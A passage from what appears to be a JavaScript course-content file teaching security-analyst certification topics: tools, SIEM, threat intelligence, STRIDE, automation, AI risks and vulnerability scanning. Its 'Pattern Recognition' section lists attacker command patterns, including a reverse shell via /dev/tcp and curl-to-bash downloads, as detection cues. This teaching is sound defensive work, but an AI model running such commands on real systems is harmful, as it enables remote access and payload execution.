          "A long string of random letters ending in = or ==, or a PowerShell command with -enc = Base64, decode with CyberChef (the PowerShell -enc payload is Base64 of UTF-16 text). Any question about decoding, deobfuscating, or converting data without writing code = CyberChef. Base64 is not encryption, so it gives no protection.",
      },
      {
        heading: "Packet Analysis",
        explain:
          "Packet tools let you see exactly what crossed the network. Some capture, some read, some alert, and some summarize.",
        points: [
          "Wireshark: A graphical packet capture and analysis tool. You can filter, follow a TCP stream, and inspect each protocol layer.",
          "tcpdump: A command-line packet capture tool, ideal on servers without a GUI. It can save captures to a .pcap file for Wireshark.",
          "Snort: A signature-based IDS/IPS that alerts on or blocks traffic matching rules.",
          "Suricata: An IDS/IPS that was built multi-threaded. It supports protocol detection, file extraction, and Snort-style rules.",
          "Zeek: A network monitoring platform that does not rely on signatures. It writes detailed logs of connections, DNS, HTTP, and files, which are excellent for hunting and investigation.",
        ],
        remember:
          "Think of a phone line. tcpdump = recording the calls from the command line. Wireshark = a screen where you read the transcripts. Snort and Suricata = guards who sound the alarm when they hear a known bad phrase. Zeek = a note-taker who writes a summary of every conversation.",
        examTip:
          "GUI to inspect or follow a stream = Wireshark. Quick command-line capture on a remote server = tcpdump. Rule or signature alerts, or blocking in-line = Snort or Suricata (IDS alerts, IPS blocks). Rich connection, DNS, and HTTP logs for behavior analysis and threat hunting = Zeek. Capture on a server, analyze in Wireshark is a classic workflow.",
      },
      {
        heading: "Log Analysis (SIEM)",
        explain:
          "One log line means little. A SIEM gathers logs from everywhere and connects the dots.",
        points: [
          "Security Information and Event Management (SIEM): A platform that collects, normalizes, correlates, and alerts on logs from many systems. Examples: Splunk, Elastic stack (ELK: Elasticsearch, Logstash, Kibana), and Graylog.",
          "Correlation rule: A rule that joins several events into one alert, such as many failed logins followed by a success from the same IP.",
          "Typical uses: Alerting, dashboards, searching during investigations, and compliance reporting.",
        ],
        remember:
          "A SIEM is a security control room with a wall of screens. Cameras (logs) from every system feed into one room, and the software connects the dots to raise the alarm.",
        examTip:
          "Key words 'correlate', 'aggregate', 'centralized', or 'alert across multiple sources' = SIEM. One failed login means nothing, but 500 failures followed by a success from the same IP is what a correlation rule catches. A SIEM only sees what is sent to it: if a source is not ingested, there is a blind spot.",
      },
      {
        heading: "Threat-Intelligence Platforms",
        explain:
          "These platforms collect and share indicators about attackers so you can detect threats others have already seen.",
        points: [
          "Open Threat Exchange (OTX): A free, community-driven platform where researchers share indicators of compromise in 'pulses'.",
          "Malware Information Sharing Platform (MISP): An open-source platform to collect, store, and share structured threat data between organizations.",
          "Open Cyber Threat Intelligence (OpenCTI): An open-source platform that organizes intelligence as a knowledge graph and links actors, malware, and campaigns.",
        ],
        remember:
          "A neighborhood-watch group chat. OTX = the public community board where anyone posts warnings. MISP = a trusted group where organizations swap detailed structured reports. OpenCTI = the wall of photos and red string that connects who is behind what.",
        examTip:
          "Crowdsourced IoCs from researchers as 'pulses' = OTX. Sharing structured threat data between organizations = MISP. Organizing, linking, and visualizing intelligence as a knowledge graph = OpenCTI. Imported indicators still need analysis and relevance checking before you block anything.",
      },
      {
        heading: "Endpoint Security",
        explain:
          "Endpoint tools watch and control individual devices, where most attacks eventually run.",
        points: [
          "Endpoint Detection and Response (EDR): Monitors endpoint behavior, detects threats, and lets you investigate and respond (isolate the host, kill a process, collect data).",
          "Extended Detection and Response (XDR): Extends EDR by correlating data from endpoints, email, network, identity, and cloud.",
          "Mobile Device Management (MDM): Enforces policy on mobile devices, including passcodes, encryption, and remote wipe.",
        ],
        remember:
          "EDR is a bodyguard on each laptop and server, watching everything and able to lock the door. XDR is the head of security who also sees email, network, and cloud so the whole picture comes together. MDM is the rulebook and remote control for company phones.",
        examTip:
          "Isolate a host, kill a process, or investigate endpoint activity = EDR. Correlate endpoint plus email plus network plus cloud into one story = XDR. Lost phone, enforce passcode, or remote wipe = MDM. A host isolated by EDR can still talk to the EDR console, which is how you keep investigating.",
      },
      {
        heading: "Domain and IP Reputation",
        explain:
          "Before trusting a domain or IP address, check who owns it, how old it is, where it is, and whether others reported it.",
        points: [
          "WHOIS: Shows registration details such as registrar, creation date, and name servers. Some data is hidden by privacy services.",
          "AbuseIPDB: A database of IP addresses reported for malicious activity, with a confidence score.",
          "Geolocation by IP Address (GEO-IP): Estimates the country or city of an IP address. It is approximate, and VPNs or proxies can hide the real location.",
        ],
        remember:
          "Checking a stranger before you trust them. WHOIS = ID check (who owns it, when was it created?). AbuseIPDB = criminal record check (has anyone reported it?). GEO-IP = address check (where is it coming from?).",
        examTip:
          "A domain registered a few days ago that mimics a brand = suspicious, check WHOIS. Need to know whether an IP has been reported for attacks = AbuseIPDB. Login from an unexpected country, or testing impossible travel = GEO-IP. GEO-IP is approximate, so it supports a finding but does not prove one.",
      },
      {
        heading: "File Analysis",
        explain:
          "You can learn a lot about a suspicious file without running it, and you can find related files by pattern.",
        points: [
          "Strings: Extracts readable text from a file, which can reveal URLs, IP addresses, commands, or file paths inside malware.",
          "VirusTotal: Checks files, URLs, domains, and hashes against many antivirus engines and other sources.",
          "Yet Another Recursive Acronym (YARA): A rule language that describes patterns (text, bytes, conditions) to identify and classify malware families.",
          "Hash lookup: Hashing a file (SHA-256) and searching for the hash is safer than uploading the file.",
        ],
        remember:
          "Strings = reading the text on the outside of a suspicious package. VirusTotal = asking 70 antivirus experts for a second opinion. YARA = a wanted poster that matches any file with the same suspicious features.",
        examTip:
          "Pull readable URLs, IPs, or commands from a binary without running it = Strings (static analysis). Check a hash or URL against many engines = VirusTotal; do not upload sensitive or confidential files because submissions can be seen by others. Write rules to match a malware family by pattern = YARA. Looking up a hash gives a quick answer without sharing the file.",
      },
      {
        heading: "Sandboxing",
        explain:
          "A sandbox lets you run an unknown file safely and watch what it does, which is called dynamic analysis.",
        points: [
          "Joe Sandbox: A commercial automated malware analysis platform that reports file, registry, process, and network behavior.",
          "Cuckoo Sandbox: An open-source automated malware analysis system that runs files in an isolated environment and records their behavior.",
          "Limitation: Some malware detects a sandbox or waits for a delay or user action, so it can stay quiet.",
        ],
        remember:
          "A sandbox is a bomb-disposal chamber. You open the suspicious package inside a sealed room, watch what it does (files, registry, network), and nothing escapes into the real world.",
        examTip:
          "Safely run an unknown file to watch its behavior = sandbox (dynamic analysis). Reading strings or hashes without running it = static analysis. Joe Sandbox is commercial and Cuckoo is open source. A clean sandbox result does not prove a file is safe, because evasive malware may hide.",
      },
      {
        heading: "Pattern Recognition",
        explain:
          "Analysts search huge logs by pattern and read attacker commands to understand intent.",
        points: [
          "Regular expressions (regex): Patterns that describe text, used to find IP addresses, emails, hashes, or error strings in large data.",
          "Interpreting suspicious commands: Recognizing commands that attackers use for execution, download, persistence, or remote shells.",
          "Red-flag commands: powershell -enc (hidden encoded script), certutil -urlcache (file download), curl or wget piped into bash (remote script run), nc or bash -i >& /dev/tcp/ (reverse shell), schtasks or crontab entries (persistence).",
        ],
        remember:
          "Regex is a super-powered Ctrl+F: instead of searching for one word, you describe a shape, like 'four groups of digits separated by dots', and it finds every IP address in the log. Command analysis is reading the attacker's handwriting.",
        examTip:
          "Extract all IPs, emails, or hashes from a big log = regex. A command that downloads and pipes straight into a shell = remote script execution. bash -i >& /dev/tcp/IP/PORT = reverse shell. certutil downloading a file = LOLBin abuse. Know the intent of each command, not only its name.",
      },
      {
        heading: "Email Analysis",
        explain:
          "Email headers and DNS records show whether a message is genuine and whether the sender is trustworthy.",
        points: [
          "MXToolbox: A diagnostic site for MX records, SPF, DKIM, DMARC, blacklist checks, and email header analysis.",
          "Header review: Read the Received lines (bottom to top is the delivery path), Return-Path, Reply-To, and the authentication results.",
        ],
        remember:
          "MXToolbox is the email detective. Paste in a domain or header and it tells you where the mail came from, whether the domain is on a blacklist, and whether it passes the safety checks.",
        examTip:
          "Verify SPF, DKIM, and DMARC, check MX records, run a blacklist lookup, or analyze a header for a spoofed sender = MXToolbox. A phishing email 'from the CEO': check the Received chain, the Reply-To mismatch, and whether the sending server is authorized for that domain.",
      },
      {
        heading: "User and Entity Behavior Analysis (UEBA)",
        explain:
          "UEBA learns what normal looks like for each user and device, then flags deviations that signature tools miss.",
        points: [
          "Open User and Entity Behavior Analytics (OpenUBA): An open-source platform that baselines behavior and detects anomalies.",
          "Typical detections: Insider threats, compromised accounts, unusual data downloads, off-hours logins, and abnormal access to resources.",
        ],
        remember:
          "A store clerk who knows every regular customer. When Sam, who always shops at 10 AM, shows up at 3 AM and asks for the safe, the clerk knows something is off. UEBA learns 'normal' and flags the change.",
        examTip:
          "Baselining normal behavior, insider threats, or a user suddenly downloading huge amounts of data at odd hours = UEBA. It catches things signatures miss because nothing is 'known bad', just unusual. Expect false positives while the baseline is still learning.",
      },
      {
        heading: "File Formats",
        explain:
          "Security data comes in a few common formats. You should recognize each at a glance.",
        points: [
          "JSON (JavaScript Object Notation): Key-value pairs in curly braces. Common for APIs, cloud logs, and tool output.",
          "XML (Extensible Markup Language): Data wrapped in angle-bracket tags. Common in configuration files and SAML.",
          "YAML (YAML Ain't Markup Language, listed by CompTIA as 'Yet Another Markup Language'): Indentation-based configuration used by Kubernetes, automation playbooks, and Sigma rules.",
          "EVTX: The native Windows Event Log file format, opened in Event Viewer.",
        ],
        remember:
          "Spot them by looks. JSON = curly braces and \"key\": \"value\". XML = <tags> that open and close. YAML = clean indentation with no braces. EVTX = the Windows event log file.",
        examTip:
          "Cloud or API log in {\"key\": \"value\"} form = JSON. Opening and closing tags = XML. Indentation-based config for Kubernetes or a Sigma rule = YAML (a wrong indent breaks it). Windows Security, System, or Application logs = EVTX. Windows event 4625 is a failed logon and 4624 is a successful logon.",
      },
      {
        heading: "Programming and Scripting Languages",
        explain:
          "Analysts automate repetitive work and read attacker scripts. Know which language fits which job.",
        points: [
          "Python: A cross-platform language for automation, log parsing, API calls, and analysis.",
          "PowerShell: The Windows command-line and scripting language for administration. Attackers also abuse it.",
          "Shell script: Bash and similar scripts to automate tasks on Linux and Unix.",
        ],
        remember:
          "Python is the all-purpose Swiss Army knife that works anywhere. PowerShell is the Windows toolbox (and a favorite of attackers). Shell or Bash is the Linux toolbox.",
        examTip:
          "Parse logs, call APIs, or automate across platforms = Python. Windows administration, or an attack using built-in tools = PowerShell. Process logs or automate on Linux = Shell or Bash. PowerShell is both an admin tool and an attacker tool, so context decides whether it is normal.",
         
      },
    ],
  },
  {
    id: "domain-1-4",
    title: "Threat Intelligence and Threat Hunting",
    domain: "Domain 1.0",
    domainName: "Security Operations",
    module: "1.4",
    moduleName: "Threat Intelligence and Hunting",
    description:
      "Threat actors, TTPs, Pyramid of Pain, MITRE ATT&CK, confidence levels, collection sources, IoCs, threat hunting, STRIDE, threat mapping, and cyber deception.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: Crosshair,
    estimatedTime: "90 minutes",
    sections: [
      {
        heading: "Threat Actors",
        explain:
          "Knowing who attacks, and why, helps you predict what they will do and how long they will stay.",
        points: [
          "Advanced Persistent Threat (APT): A skilled, well-funded group (often nation-state) that breaks in, stays hidden for months, and quietly steals data or conducts espionage.",
          "Insider threat: An employee, contractor, or trusted person who harms the organization, either intentionally (malicious) or unintentionally (careless or tricked).",
          "Other actor types seen in scenarios: Hacktivists (ideology, defacement, leaks), organized crime (money, ransomware, fraud), and unskilled attackers or 'script kiddies' (use ready-made tools for curiosity or reputation).",
        ],
        remember:
          "An APT is a professional spy who sneaks in, hides for months, and quietly copies secrets. An insider already has the house keys, so no break-in is needed. One is patient and outside, the other is trusted and inside.",
        examTip:
          "Nation-state, long-term, stealthy, well-funded, or espionage = APT. Employee, contractor, or former staff with access = insider threat. A user who clicks a phishing link by accident is still an unintentional insider threat. Quick money and encrypted files = organized crime. Defaced website with a political message = hacktivist.",
      },
      {
        heading: "Tactics, Techniques, and Procedures (TTPs)",
        explain:
          "TTPs describe attacker behavior at three levels of detail. They are the most useful kind of intelligence because behavior is hard to change.",
        points: [
          "Tactics: The attacker's goal at a stage (for example Persistence or Exfiltration). It answers WHY.",
          "Techniques: The method used to reach the goal (for example Scheduled Task or Phishing). It answers HOW.",
          "Procedures: The exact steps, tools, and commands a specific group uses to carry out a technique. It answers WHAT EXACTLY this group does.",
          "MITRE ATT&CK: A public knowledge base of real-world attacker tactics, techniques, and sub-techniques. It is used to describe behavior, plan detections, and test defenses. The ATT&CK Navigator can color it as a heat map.",
        ],
        remember:
          "A bank robbery. Tactic = the goal (get the money). Technique = the method (go through the vault door). Procedure = the exact recipe (this crew, this drill, this time).",
        examTip:
          "Goal = tactic. Method = technique. Exact group-specific implementation = procedure. 'Map observed behavior to a common language' = MITRE ATT&CK. 'Persistence' is a tactic; 'Scheduled Task' is a technique for it. ATT&CK is not a strict sequence: attackers can skip or repeat tactics.",
      },
      {
        heading: "Pyramid of Pain, Heat Maps, and Attribution",
        explain:
          "Not all indicators are equal. Blocking some annoys the attacker a little; blocking others forces them to change how they work.",
        points: [
          "Pyramid of Pain: Ranks indicators by how hard it is for the attacker to change them, from easiest to hardest: hash values, IP addresses, domain names, network and host artifacts, tools, and TTPs.",
          "Heat map: A visual that highlights where risk or attack activity is highest. On ATT&CK it can show which techniques you detect well and which you miss.",
          "Attribution: Identifying who is behind an attack. It is difficult and uncertain, because attackers reuse tools, use proxies, and plant false flags.",
        ],
        remember:
          "Blocking a hash is like banning one robber's shoelaces: they buy new shoes in a minute. Blocking their TTPs is like banning their whole method: they must learn a new profession. The higher on the pyramid, the more it hurts.",
        examTip:
          "Order, easy to hard for the attacker to change: Hash, IP, Domain, Artifacts, Tools, TTPs. Detecting TTPs causes the most pain. Heat map of detection coverage = find gaps. Attribution should never be stated as certain. A question about the 'most effective, longest-lasting detection' = behavior/TTP based.",
      },
      {
        heading: "Confidence-Level Impacts",
        explain:
          "Intelligence is only useful if you can trust it and use it in time. Three qualities decide how much confidence to place in it.",
        points: [
          "Timeliness: The intelligence arrives quickly enough to act on before damage is done, and the indicators are still active.",
          "Relevance: The intelligence relates to your industry, technology, and environment.",
          "Accuracy: The information is correct and reliable, with few false positives.",
        ],
        remember:
          "A weather forecast. If it arrives after the storm (timeliness), is for a different city (relevance), or is often wrong (accuracy), you will not plan around it. Intel works the same way.",
        examTip:
          "Old indicators for infrastructure the attacker abandoned = timeliness problem. A report about a Linux-only threat when you run only Windows = relevance problem. Lots of false positives or unverified claims = accuracy problem. Low confidence means verify before you act, and do not auto-block on weak intel.",
      },
      {
        heading: "Collection Methods and Sources",
        explain:
          "Threat intelligence comes from public, private, and shared sources. Each has a different cost and trust level.",
        points: [
          "Open-Source Intelligence (OSINT): Information from public sources such as news, social media, WHOIS, public databases, and paste sites.",
          "Closed-source intelligence: Information from private, paid, or restricted sources, such as vendor subscriptions, dark-web monitoring, and government reports.",
          "Threat intelligence sharing: Exchanging indicators with trusted groups, such as ISACs (industry sharing groups), or through platforms like MISP and OTX.",
        ],
        remember:
          "OSINT = reading the public noticeboard. Closed-source = a paid private newsletter or secret briefing. Sharing = neighbors telling each other which houses were burgled so everyone locks up.",
        examTip:
          "Free and public (news, social media, WHOIS) = OSINT. Paid feeds or restricted reports = closed-source. Industry group exchanging indicators (an ISAC, MISP, OTX) = threat intelligence sharing. OSINT is cheap but must be verified; shared intel is only as good as its relevance to you.",
      },
      {
        heading: "Indicators of Compromise (IoC): Lifecycle",
        explain:
          "An IoC is evidence that a system may be compromised. Using IoCs well means collecting, analyzing, and then applying them.",
        points: [
          "Collection: Gathering indicators from logs, incident response, threat feeds, and sharing communities.",
          "Analysis: Checking whether indicators are really malicious and relevant, using tools such as VirusTotal and AbuseIPDB, and removing duplicates and false positives.",
          "Application and usage: Loading validated indicators into the SIEM, firewall, EDR, or DNS filters to detect, alert, or block, and to hunt for past activity.",
        ],
        remember:
          "IoCs are fingerprints at a crime scene. First collect the prints, then analyze them (do they match a known criminal?), then put the suspect on the watchlist in your SIEM, firewall, or EDR.",
        examTip:
          "Follow the order: collect, analyze, apply. Gathering hashes and IPs from logs = collection. Checking whether they are really malicious = analysis. Loading them into the SIEM or firewall = application. Skipping analysis causes false positives and can block legitimate services.",
      },
      {
        heading: "Types of IoCs",
        explain:
          "IoCs come in two broad types. One is a single clue, the other is a pattern.",
        points: [
          "Atomic: A single observable value that cannot be broken down, such as an IP address, domain, file hash, or email address.",
          "Behavioral: A pattern of activity that suggests malicious intent, such as many failed logins then a success, Word launching PowerShell, or large night-time uploads.",
        ],
        remember:
          "Atomic is one fingerprint. Behavioral is a habit: 'this person always checks the cameras, picks the lock, and leaves at 3 AM.' A fingerprint is easy to change, but a habit is hard to hide.",
        examTip:
          "A single value you can copy and paste (IP, hash, domain, email) = atomic. A sequence or pattern of actions = behavioral. Behavioral indicators are higher on the Pyramid of Pain, last longer, and are harder for the attacker to change, but they are harder to write detections for.",
      },
      {
        heading: "Threat Hunting",
        explain:
          "Hunting is a proactive search for threats that automated tools did not alert on.",
        points: [
          "Hypothesis-driven: The hunter starts with an idea, for example 'an attacker may be using scheduled tasks for persistence', and searches the data for it.",
          "Sources: Threat intelligence, ATT&CK techniques, and anomalies found through the SIEM, EDR, or UEBA.",
          "Outcome: Either a confirmed incident, a new detection rule, a closed visibility gap, or a documented 'nothing found'.",
        ],
        remember:
          "Alerts are the smoke alarm that rings when there is smoke. Hunting is the inspector walking through the building looking for wiring that could start a fire before any alarm goes off.",
        examTip:
          "Proactive search assuming a breach already happened = threat hunting. Start from a hypothesis, intelligence, or an ATT&CK technique. A successful hunt often ends by turning the finding into a new detection rule or playbook, which feeds back into efficiency (Module 1.5).",
      },
      {
        heading: "Threat Modeling (STRIDE)",
        explain:
          "STRIDE is a checklist for finding what could go wrong with a system. Each letter is a type of threat.",
        points: [
          "Spoofing: Pretending to be someone or something else (violates authentication).",
          "Tampering: Modifying data, code, or configuration without permission (violates integrity).",
          "Repudiation: Denying an action when there is no proof (violates non-repudiation).",
          "Information disclosure: Exposing data to people who should not see it (violates confidentiality).",
          "Denial of service: Making a service unavailable (violates availability).",
          "Elevation of privilege: Gaining more rights than allowed (violates authorization).",
        ],
        remember:
          "S = a fake name tag. T = changing the numbers in the ledger. R = 'it was not me' with no proof. I = a secret left on the open table. D = a crowd blocking the shop door. E = a visitor walking into the manager's office.",
        examTip:
          "Forged login or spoofed email sender = Spoofing. Altered file or database record = Tampering. User denies an action and there are no logs = Repudiation (fix with logging and digital signatures). Data leak = Information disclosure. Flooded service = DoS. Normal user becomes admin = Elevation of privilege.",
      },
      {
        heading: "Threat Mapping",
        explain:
          "Threat mapping links threats and techniques to your own assets and controls so you can see where you are exposed.",
        points: [
          "Threat mapping: Associating known threats, attack techniques (often ATT&CK), vulnerabilities, and your security controls to find coverage gaps.",
          "Result: A prioritized view of where to add detection or protection first.",
        ],
        remember:
          "A treasure map in reverse. You draw every path an attacker could take (threats and techniques), then mark where your guards stand (controls). Any path with no guard is a gap to fix.",
        examTip:
          "Linking techniques used by relevant threat actors to your assets and the controls that cover them = threat mapping. The goal is to decide which gap to close first. Pair it with a heat map to show covered and uncovered techniques.",
      },
      {
        heading: "Cyber Deception",
        explain:
          "Deception places bait where only an intruder would touch it. Any interaction is suspicious, which gives high-confidence alerts.",
        points: [
          "Honeypot: A decoy system designed to attract attackers and record what they do.",
          "Honeynet: A network of multiple honeypots simulating a realistic environment.",
          "Decoy assets: Fake files, databases, or servers placed in the environment to detect unauthorized access.",
          "Honeytoken and fake credentials: Fake accounts, passwords, API keys, or records that no legitimate user should ever use. Use triggers an alert.",
        ],
        remember:
          "Bait in a trap. A honeypot is a fake jar of honey that attracts the bear. A honeynet is a whole fake village. A honeytoken is a planted wallet with a tracker inside. No real employee should touch it, so anyone who does is an intruder.",
        examTip:
          "One decoy system = honeypot. A network of decoys = honeynet. A fake credential, file, or record that should never be used = honeytoken. Any interaction with a decoy is suspicious, so alerts have very few false positives and you can study attacker behavior safely. Isolate decoys so they cannot be used to attack real systems.",
      },
    ],
  },
  {
    id: "domain-1-5",
    title: "Efficiency and Process Improvement",
    domain: "Domain 1.0",
    domainName: "Security Operations",
    module: "1.5",
    moduleName: "Efficiency and Process Improvement",
    description:
      "Playbooks and runbooks, SOAR and automation, infrastructure as code, data enrichment, alert tuning, dashboards, APIs, webhooks, and plug-ins.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: Workflow,
    estimatedTime: "65 minutes",
    sections: [
      {
        heading: "Standardize Processes",
        explain:
          "When every analyst handles incidents differently, results are inconsistent and slow. Standard documents fix that.",
        points: [
          "Team coordination: Standard procedures make sure everyone follows the same steps, speak the same language, and hand over work cleanly.",
          "Playbook: A documented, scenario-level plan for responding to a type of event (phishing, ransomware, data breach), including decisions and roles.",
          "Runbook: Detailed, step-by-step technical instructions for a specific routine task (isolate a host, block an IP, reset a password).",
        ],
        remember:
          "A sports team. The playbook is the game plan for a situation ('if we get a phishing report, here is how we respond'). The runbook is the exact instructions for one move ('how to isolate a host, click by click'). When everyone follows the same plan, nobody improvises under pressure.",
        examTip:
          "Responding to a TYPE of incident with defined steps and roles = playbook. Detailed technical steps for ONE routine task = runbook. New analysts handle the same alert differently each time = standardize with playbooks and runbooks. Playbook = what and who; runbook = exactly how.",
      },
      {
        heading: "Automation and Orchestration",
        explain:
          "Automating routine work frees analysts for decisions and cuts response time.",
        points: [
          "Automation: One tool performing a task automatically (for example auto-blocking a bad IP).",
          "Orchestration: Coordinating many tools and steps into one workflow (alert, enrich, open ticket, notify, block).",
          "Security Orchestration, Automation, and Response (SOAR): A platform that connects security tools and runs automated workflows, usually triggered by playbooks.",
          "Infrastructure as Code (IaC): Defining and deploying infrastructure from code (for example Terraform) so environments are consistent, repeatable, and reviewable. Scanners like Checkov can check IaC before deployment.",
        ],
        remember:
          "A kitchen. Automation = one machine doing one job (a dishwasher). Orchestration = the head chef coordinating all machines and cooks so the meal comes out together. SOAR = that head chef for your security tools. IaC = a written recipe, so every kitchen you open comes out identical.",
        examTip:
          "One task done automatically = automation. Many tools working together in one workflow = orchestration, usually through SOAR. Reduce analyst workload and response time = SOAR. Build identical, repeatable environments and avoid manual misconfiguration = IaC. Automate low-risk, repeatable steps and keep a human approval for high-impact actions like isolating a production server.",
      },
      {
        heading: "Data Enrichment, Alert Tuning, and Dashboards",
        explain:
          "Raw alerts lack context and create noise. Enrichment adds meaning, tuning removes noise, and dashboards show the big picture.",
        points: [
          "Data enrichment: Adding context to data, such as GEO-IP, IP reputation, asset owner, user role, or vulnerability status.",
          "Rule and alert tuning: Adjusting thresholds, adding exceptions, and refining logic to reduce false positives while still catching real attacks.",
          "Dashboard creation: Building visual summaries of alerts, trends, and metrics for analysts or management.",
        ],
        remember:
          "A bare IP address is just a number, but add 'owned by a hosting company, reported 50 times, in a country we never use' and it becomes a story (enrichment). Tuning is adjusting a smoke alarm so toast does not set it off. A dashboard is the car dashboard: speed and warning lights at a glance.",
        examTip:
          "Adding GeoIP, reputation, or asset owner to an alert = enrichment. Too many false positives or alert fatigue = tune the rule (thresholds, exceptions); do not simply turn it off. Quick visual of metrics or trends = dashboard. Over-tuning can create false negatives, so test changes.",
      },
      {
        heading: "Technology and Tool Integration",
        explain:
          "Security tools are most powerful when they talk to each other. APIs, webhooks, and plug-ins are the connectors.",
        points: [
          "APIs: Interfaces that let one tool request data from, or send commands to, another. The caller asks and the other tool answers (pull).",
          "Webhooks: Automatic notifications sent when an event happens, so the other system is pushed the data immediately (push).",
          "Plug-ins: Extensions that add features or integrations to an existing tool, such as a threat-feed connector for a SIEM.",
        ],
        remember:
          "An API is you phoning the restaurant to ask what is on the menu (you ask, they answer). A webhook is the restaurant texting you the moment your table is ready (they notify you). A plug-in is a new attachment you snap onto a tool you already own.",
        examTip:
          "Pull data or send a command on request = API. Notify automatically when an event happens (a new alert triggers a Slack message or SOAR workflow) = webhook. Add a feature or connector to an existing tool = plug-in. Pull = API, push = webhook. Protect API keys and tokens used for integrations.",
      },
    ],
  },
  {
    id: "domain-1-6",
    title: "AI in Security Operations",
    domain: "Domain 1.0",
    domainName: "Security Operations",
    module: "1.6",
    moduleName: "AI in Security Operations",
    description:
      "AI risks such as hallucinations, data exposure, model poisoning, and malicious prompts, plus governance and practical use cases for analysts.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: Bot,
    estimatedTime: "60 minutes",
    sections: [
      {
        heading: "AI Risks",
        explain:
          "AI can speed analysts up, but it can also be wrong, leak data, or be manipulated. You must know the four risks the exam names.",
        points: [
          "Hallucinations: The AI produces confident but false output, such as an invented CVE, IP address, or command.",
          "Data exposure: Sensitive or proprietary data entered into an AI tool is stored, shared, or used for training outside your control.",
          "Model poisoning: An attacker corrupts the training data so the model behaves incorrectly or carries a hidden weakness.",
          "Malicious prompts: Crafted inputs (prompt injection or jailbreaks) that trick an AI into ignoring its rules, revealing data, or taking unwanted actions.",
        ],
        remember:
          "AI is a very confident new intern. Hallucination = the intern makes up an answer instead of admitting they do not know. Data exposure = the intern accidentally shares company secrets with outsiders. Model poisoning = someone slipped fake facts into the intern's textbook. Malicious prompt = a stranger sweet-talking the intern into breaking the rules.",
        examTip:
          "AI gives a confident answer with a fake source, IP, or CVE = hallucination (always verify). Analyst pastes customer data or source code into a public AI tool = data exposure. Attacker corrupts the training data = model poisoning (happens before or during training). Crafted input that tricks the AI at run time = malicious prompt. Poisoning attacks the TRAINING; malicious prompts attack the RUNNING model.",
      },
      {
        heading: "Governance",
        explain:
          "Governance is the rulebook for using AI at work, so benefits are gained without breaking laws or leaking data.",
        points: [
          "Legal or regulatory compliance: AI use must follow laws and standards on privacy and data protection (for example GDPR, HIPAA), including where data is processed and stored.",
          "AI usage policies: Written rules covering approved tools, what data may be entered, who reviews the output, and how use is logged and monitored.",
        ],
        remember:
          "Compliance = obeying the law of the land. Usage policy = your company's house rules: which AI tools are approved, what data may go in, and who checks the output.",
        examTip:
          "Staff pasting sensitive data into unapproved AI tools = the fix is an AI usage policy (approved tools, data rules, training) plus controls such as DLP. Concern about privacy laws or where data is stored = legal and regulatory compliance. Good governance answers involve policy, approval, and human review, not banning AI completely.",
      },
      {
        heading: "Use Cases",
        explain:
          "AI is best at processing large volumes and drafting. The analyst stays responsible for decisions.",
        points: [
          "Comparing artifacts: Finding similarities and differences between files, scripts, samples, or hashes.",
          "Analyzing log files: Summarizing huge logs and spotting anomalies faster than manual review.",
          "Document creation: Drafting reports, incident summaries, policies, and procedures.",
          "Incident investigation: Suggesting patterns, possible causes, and attack paths from evidence.",
          "Event correlation: Linking events from different tools into one story.",
          "Automation and orchestration: Automating repetitive steps and coordinating tools to speed response.",
        ],
        remember:
          "AI is a tireless assistant that never gets bored of reading. It can scan a million log lines, spot which files look alike, and draft the report, so the human can focus on decisions. The assistant helps; the analyst stays in charge.",
        examTip:
          "Best-fit AI tasks: reading huge volumes of logs, comparing artifacts, correlating events, drafting reports, and automating repetitive steps. The safe answer keeps a human in the loop: AI suggests, the analyst verifies. Be wary of answers where AI makes final decisions alone or handles sensitive data without controls.",
      },
    ],
  },
  // ===================== DOMAIN 2.0 VULNERABILITY MANAGEMENT (26%) =====================
  {
    id: "domain-2-1",
    title: "Vulnerability Discovery and Scanning",
    domain: "Domain 2.0",
    domainName: "Vulnerability Management",
    module: "2.1",
    moduleName: "Vulnerability Discovery",
    description:
      "Asset inventory, planning considerations, scan types (passive vs active, internal vs external, agent vs agentless, credentialed vs non-credentialed), discovery scanning, and security baseline scanning.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: Crosshair,
    estimatedTime: "75 minutes",
    sections: [
      {
        heading: "Asset Inventory",
        explain:
          "Asset inventory is the foundation of vulnerability management. You cannot scan or protect what you do not know you have.",
        points: [
          "Asset inventory: A maintained list of all devices, systems, applications, cloud resources, IoT devices, and infrastructure.",
          "Timing: The inventory must exist before scanning so scans cover everything that matters.",
          "Maintenance: The inventory must be updated regularly as systems are added, changed, or retired.",
          "Shadow IT: Systems or cloud services used without IT knowledge, which are missing from the inventory and so never scanned.",
        ],
        remember:
          "A teacher taking attendance. If a student is not on the list, nobody notices when they go missing. An asset missing from the inventory never gets scanned, so its vulnerabilities stay hidden. Inventory first, scanning second.",
        examTip:
          "Scan results look incomplete, or a breach came through a server nobody knew about (shadow IT, a forgotten cloud instance, an unmanaged IoT device) = the root cause is an incomplete asset inventory. The fix is to discover and document assets, then keep the list updated. Discovery scans feed the inventory.",
      },
      {
        heading: "Planning Considerations",
        explain:
          "A scan that crashes a production system is a self-inflicted incident. Good planning protects the business.",
        points: [
          "Scheduling: Choose when scans run to reduce disruption. Critical systems may be scanned more often.",
          "Operations: Make sure scanning does not interrupt business processes. Coordinate with the operations team.",
          "Performance: Scans use CPU, memory, and bandwidth. Heavy scans can slow systems and networks.",
          "Sensitivity levels: Classify systems and data so scan settings fit the importance and fragility of each.",
          "Segmentation: Scan network zones separately, with scanners placed so they can reach each zone.",
          "Regulatory requirements: Standards decide how and how often to scan. PCI DSS requires internal and external scans at least quarterly, with external scans by an Approved Scanning Vendor. HIPAA requires regular risk analysis.",
        ],
        remember:
          "A building inspection. You do not inspect the hospital during surgery. Pick the right time (scheduling), avoid disturbing patients (operations and performance), treat the operating room differently from the lobby (sensitivity), inspect one wing at a time (segmentation), and follow the inspector's rulebook (regulations).",
        examTip:
          "Scan slows a production app = performance or operations: reschedule to off-hours or lower the intensity. Payment card data = PCI DSS. Patient data = HIPAA. Zones with different risk = segmentation (and a scanner in each zone). Always coordinate with the operations team before scanning fragile or critical systems such as OT.",
      },
      {
        heading: "Scan Types: Passive vs Active",
        explain:
          "Passive scanning only observes. Active scanning interacts with targets, so it finds more but carries more risk.",
        points: [
          "Passive scan: Monitors network traffic and system activity without sending probes. It is low risk but can only see what happens to pass by.",
          "Active scan: Sends probes and requests to targets to find vulnerabilities. It is more complete but can affect performance or stability.",
